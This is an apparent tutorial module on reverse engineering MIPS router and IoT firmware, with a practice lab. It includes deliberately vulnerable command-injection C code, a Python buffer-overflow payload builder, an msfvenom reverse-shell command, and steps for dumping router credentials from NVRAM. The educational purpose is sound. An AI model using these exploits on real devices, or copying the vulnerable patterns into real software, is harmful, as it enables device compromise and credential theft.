# MIPS Architecture Reverse Engineering for IoT

## Learning Objectives
- Understand MIPS architecture and its prevalence in networking IoT devices
- Reverse engineer MIPS binaries from routers, cameras, and embedded devices
- Identify vulnerability patterns specific to MIPS IoT firmware
- Debug and exploit MIPS binaries using GDB and QEMU
- Handle MIPS-specific challenges (delay slots, cache coherency, PIC)

## 1. MIPS Architecture Fundamentals

### 1.1 MIPS in IoT
```
MIPS Variants in IoT:
┌─────────────────────────────────────────────────────┐
│ Architecture │ Bits │ Endian │ Common Devices        │
├─────────────────────────────────────────────────────┤
│ MIPS32 R1    │ 32   │ Big    │ Older routers         │
│ MIPS32 R2    │ 32   │ Both   │ Most routers/cameras  │
│ MIPS64       │ 64   │ Both   │ Enterprise routers    │
│ microMIPS    │ 32   │ Both   │ Space-constrained IoT │
│ MIPS I       │ 32   │ Big    │ Legacy embedded       │
└─────────────────────────────────────────────────────┘

Common MIPS SoCs in IoT:
- MediaTek MT7621/7628: WiFi routers
- Qualcomm Atheros QCA9533: Access points
- Realtek RTL8196: Budget routers
- Broadcom BCM63xx: DSL modems
- Cavium Octeon: Enterprise networking
- Ingenic JZ4780: IP cameras

Endianness Note:
- MIPS Big Endian (MIPSEB): Traditional, many older devices
- MIPS Little Endian (MIPSEL): Growing popularity
- CRITICAL: Must know endianness before analysis
```

### 1.2 MIPS Register Set
```
MIPS32 Registers:
┌──────┬──────┬──────────────────────────────────┐
│ Reg  │ Name │ Purpose                           │
├──────┼──────┼──────────────────────────────────┤
│ $0   │ $zero│ Always zero (hardwired)           │
│ $1   │ $at  │ Assembler temporary               │
│ $2-$3│ $v0-1│ Return values                     │
│ $4-$7│ $a0-3│ Function arguments                │
│ $8-$15│$t0-7│ Temporaries (caller-saved)        │
│ $16-$23│$s0-7│ Saved registers (callee-saved)   │
│ $24-$25│$t8-9│ More temporaries                 │
│ $26-$27│$k0-1│ Kernel reserved                  │
│ $28  │ $gp  │ Global Pointer                    │
│ $29  │ $sp  │ Stack Pointer                     │
│ $30  │ $fp  │ Frame Pointer                     │
│ $31  │ $ra  │ Return Address                    │
│      │ $hi  │ Multiply/divide result high       │
│      │ $lo  │ Multiply/divide result low        │
│      │ $pc  │ Program Counter                   │
└──────┴──────┴──────────────────────────────────┘

Calling Convention:
- $a0-$a3: First 4 arguments
- $v0: Return value
- $ra: Return address (like ARM's LR)
- $sp: Stack grows downward
- $gp: Points to global data (important for PIC)
```

### 1.3 Essential MIPS Instructions
```asm
; === MIPS Common Instructions ===

; Data Movement
li    $t0, 0x41        ; Load immediate
la    $t0, string_addr ; Load address
lw    $t0, 0($sp)      ; Load word from stack
sw    $t0, 0($sp)      ; Store word to stack
move  $t0, $t1         ; Register copy (pseudo: or $t0, $t1, $zero)

; Arithmetic
add   $t0, $t1, $t2    ; $t0 = $t1 + $t2
addi  $t0, $t1, 10     ; $t0 = $t1 + 10
sub   $t0, $t1, $t2    ; $t0 = $t1 - $t2

; Compare and Branch
beq   $t0, $t1, label  ; Branch if equal
bne   $t0, $t1, label  ; Branch if not equal
slt   $t0, $t1, $t2    ; Set if less than
slti  $t0, $t1, 10     ; Set if less than immediate

; Function Calls
jal   function          ; Jump and Link (saves return to $ra)
jr    $ra               ; Return (jump to $ra)
jalr  $t0               ; Call function pointer

; CRITICAL: Delay Slots!
; The instruction AFTER a branch ALWAYS executes
beq   $t0, $zero, skip
nop                     ; <-- This ALWAYS executes (delay slot)
; Or the compiler may put useful work here:
bne   $t0, $zero, process
addiu $a0, $sp, 0x10   ; <-- Executes regardless of branch!

; Stack Frame
addiu $sp, $sp, -0x30   ; Allocate stack frame
sw    $ra, 0x2C($sp)    ; Save return address
sw    $fp, 0x28($sp)    ; Save frame pointer
; ... function body ...
lw    $ra, 0x2C($sp)    ; Restore return address
lw    $fp, 0x28($sp)    ; Restore frame pointer
jr    $ra                ; Return
addiu $sp, $sp, 0x30    ; Deallocate (in delay slot!)
```

## 2. MIPS RE Environment Setup

### 2.1 Cross-Compilation
```bash
# Install MIPS cross-compilers
sudo apt install -y \
  gcc-mips-linux-gnu \
  gcc-mipsel-linux-gnu \
  gcc-mips64-linux-gnuabi64 \
  gcc-mips64el-linux-gnuabi64 \
  gdb-multiarch \
  qemu-user-static \
  qemu-system-mips

# Compile for MIPS Big Endian
mips-linux-gnu-gcc -o test_mipsbe test.c \
  -fno-stack-protector -z execstack -no-pie -static

# Compile for MIPS Little Endian
mipsel-linux-gnu-gcc -o test_mipsel test.c \
  -fno-stack-protector -z execstack -no-pie -static

# Run with QEMU
qemu-mips-static ./test_mipsbe
qemu-mipsel-static ./test_mipsel

# Determine endianness of unknown binary
file unknown_binary
# Output: "ELF 32-bit MSB executable, MIPS" = Big Endian
# Output: "ELF 32-bit LSB executable, MIPS" = Little Endian

# For raw firmware, check for common patterns
hexdump -C firmware.bin | head -5
# Big Endian: instructions start with 0x27, 0x3C, 0x24
# Little Endian: byte-reversed
```

### 2.2 Ghidra MIPS Analysis
```bash
# Ghidra MIPS Setup
# Language: MIPS:BE:32:default (Big Endian)
# Or: MIPS:LE:32:default (Little Endian)

# For firmware images without ELF headers:
# 1. Determine base address (common: 0x80000000 for Linux MIPS)
# 2. File > Import > Raw Binary
# 3. Set Language: MIPS:BE:32:default
# 4. Set base address in Memory Map

# MIPS-specific Ghidra tips:
# 1. $gp resolution: Set global pointer value for proper data references
#    Window > Register Manager > Find $gp value from _start
# 2. Enable "Assume t9 is set to function entry" for PIC code
# 3. Delay slot handling is automatic in Ghidra
# 4. Check Options > Analyzers > MIPS to enable all MIPS-specific analysis
```

### 2.3 Radare2 MIPS Analysis
```bash
# Open MIPS binary
r2 -a mips -b 32 -e cfg.bigendian=true firmware.bin

# For little endian
r2 -a mips -b 32 firmware.bin

# Key analysis commands
> aaa                # Full analysis
> afl                # List all functions
> afl~system         # Find system() calls
> afl~strcpy         # Find dangerous functions
> iz~password        # Password strings
> iz~key             # Encryption key strings

# MIPS-specific: find $gp value
> /x 3c1c            # Search for "lui $gp" instruction
> s hit0_0
> pd 5               # Look for the full $gp setup

# Trace function calls
> axt sym.system     # Who calls system()?
> pdf @ sym.do_ping  # Disassemble ping function
```

## 3. MIPS-Specific Vulnerability Patterns

### 3.1 Command Injection in Router Firmware
```c
// Extremely common pattern in MIPS router firmware
// Found in web CGI handlers

// Decompiled from Ghidra (typical router ping function):
void cgi_ping(char *ip_address) {
    char command[256];
    // VULNERABILITY: No input validation
    sprintf(command, "ping -c 4 %s", ip_address);
    system(command);  // Direct shell execution
}

// Another common pattern: nvram-based injection
void apply_network_settings() {
    char *dns = nvram_get("wan_dns");
    char cmd[512];
    // DNS value from web UI stored in nvram, then used in command
    sprintf(cmd, "echo 'nameserver %s' > /etc/resolv.conf", dns);
    system(cmd);
}
```

```bash
# Finding command injection in MIPS binaries

# Method 1: Find system() cross-references
r2 -qc 'aaa; axt @ sym.imp.system' httpd_binary

# Method 2: Find sprintf + system patterns in Ghidra
# Search for: sprintf followed by system in the same function
# Decompiler view makes this easy to spot

# Method 3: String search for command templates
strings httpd_binary | grep -E "(ping|traceroute|nslookup|ifconfig|iptables).*%s"

# Common vulnerable patterns:
strings httpd_binary | grep "system\|popen\|exec"
strings httpd_binary | grep "%s" | grep -i "ping\|dns\|route\|ntp\|wget"
```

### 3.2 Buffer Overflow Exploitation on MIPS
```python
#!/usr/bin/env python3
"""
MIPS buffer overflow exploitation.
Key differences from x86:
1. Return address in $ra (saved on stack in function prologue)
2. Cache coherency issues (must flush cache for shellcode)
3. Null bytes problematic in MIPS instructions
4. No NX on many MIPS devices (stack executable)
"""

import struct

# MIPS Big Endian
def p32be(addr):
    return struct.pack('>I', addr)

# MIPS Little Endian
def p32le(addr):
    return struct.pack('<I', addr)

class MIPSExploit:
    def __init__(self, endian='little'):
        self.endian = endian
        self.pack = p32le if endian == 'little' else p32be

    def generate_payload(self, buffer_size, ra_offset, ret_addr, shellcode):
        """
        MIPS stack layout after overflow:
        [buffer][...padding...][saved $s0-$s7][saved $fp][saved $ra]
        We overwrite saved $ra to redirect execution
        """
        payload = b'A' * ra_offset      # Fill buffer + padding
        payload += self.pack(ret_addr)   # Overwrite $ra
        payload += b'\x00' * 16          # NOP sled (MIPS NOP = 0x00000000)
        payload += shellcode
        return payload

    def mips_shellcode_reverse_shell(self, ip, port):
        """MIPS Little Endian reverse shell shellcode (null-free)"""
        # This is a simplified example - real shellcode needs null-byte avoidance
        # Use msfvenom for production shellcode:
        # msfvenom -p linux/mipsle/shell_reverse_tcp LHOST=ip LPORT=port -f py -b '\x00'
        print(f"[*] Generate with: msfvenom -p linux/mips{'le' if self.endian == 'little' else 'be'}/shell_reverse_tcp LHOST={ip} LPORT={port} -f py -b '\\x00'")
        return b'\x00' * 4  # Placeholder

    def cache_flush_gadget(self):
        """
        MIPS cache coherency issue:
        After writing shellcode to stack, it may be in D-cache but not I-cache.
        Need to flush cache before executing shellcode.

        Common approach: Use sleep() as a gadget
        - sleep() causes context switch
        - Context switch flushes cache
        - After sleep returns, shellcode is in I-cache

        ROP chain: system("sleep 1") -> shellcode
        """
        print("[*] MIPS requires cache flush before shellcode execution")
        print("[*] Use sleep() gadget or find 'cache' instruction in binary")

exploit = MIPSExploit(endian='little')
payload = exploit.generate_payload(
    buffer_size=64,
    ra_offset=76,  # Offset to saved $ra
    ret_addr=0x7fff6000,  # Stack address
    shellcode=b'\x00' * 100  # Placeholder
)
print(f"[*] Payload size: {len(payload)} bytes")
```

## 4. Router-Specific MIPS Analysis

### 4.1 Analyzing httpd/goahead Web Servers
```bash
# Most MIPS routers have a web server binary
# Common names: httpd, goahead, uhttpd, mini_httpd, boa

# Extract from firmware
binwalk -e firmware.bin
find _firmware.bin.extracted -name "httpd" -o -name "goahead" -o -name "uhttpd"

# Analyze CGI handler registration
# In Ghidra, look for URL-to-function mapping tables
# Common patterns:
strings httpd | grep -E "\.cgi|\.asp|\.html|goform"

# Find the URL dispatch table
# Typically an array of structs: { url_path, handler_function, auth_required }
# In radare2:
r2 httpd
> aaa
> iz~.cgi
> iz~goform
# Then trace the XREFs to find the dispatch table

# Common vulnerable endpoints:
# /cgi-bin/ping.cgi
# /goform/setSysTime
# /goform/setDiagnosticTool
# /goform/setWanPPPoE
# /apply.cgi
# /HNAP1/
```

### 4.2 NVRAM Analysis
```bash
# MIPS routers store settings in NVRAM
# nvram_get() / nvram_set() are key functions

# Find all nvram_get calls to map configuration
r2 -qc 'aaa; axt @ sym.imp.nvram_get' httpd | head -30

# Common sensitive NVRAM keys:
# http_passwd, http_username
# wl_wpa_psk (WiFi password)
# wan_pppoe_passwd
# admin_passwd
# ddns_passwd
# vpn_server_key

# Extract NVRAM from device
# Via telnet/SSH:
nvram show > nvram_dump.txt

# Via firmware extraction:
# NVRAM partition is usually the last MTD partition
cat /dev/mtd5 > nvram.bin
# Parse with nvram-tools or strings
strings nvram.bin | grep -E "passwd|password|key|secret"
```

## 5. Hands-On Lab: MIPS Router Firmware RE

### Lab Setup
```bash
# Practice targets:
# DVRF (Damn Vulnerable Router Firmware)
git clone https://github.com/praetorian-inc/DVRF.git

# Real router firmware (download from vendor)
# Netgear, TP-Link, D-Link provide firmware updates

# Emulate MIPS router with FirmAE
git clone https://github.com/pr0v3rbs/FirmAE.git
cd FirmAE
sudo ./init.sh
sudo ./run.sh -r netgear ./firmware/WNAP320.zip
```

### Exercise Checklist
1. Determine MIPS variant and endianness of target firmware
2. Extract filesystem and locate web server binary
3. Load into Ghidra with correct MIPS settings and base address
4. Set $gp register value for proper global data resolution
5. Find the URL dispatch table and map all endpoints
6. Identify system()/popen() calls with user-controlled input
7. Extract NVRAM keys and hardcoded credentials
8. Find buffer overflow in a CGI handler
9. Develop working exploit with cache flush technique
10. Document complete vulnerability chain

## Summary
- MIPS is dominant in networking IoT (routers, modems, APs)
- Delay slots and cache coherency are unique MIPS challenges
- Return address ($ra) is the primary target for buffer overflows
- Router httpd binaries are the richest attack surface
- NVRAM stores sensitive configuration in accessible memory
- Command injection through system()/popen() is extremely prevalent
- Endianness must be correctly identified before any analysis

---
*Next: [Protocol Reverse Engineering](protocol-reverse-engineering.md)*
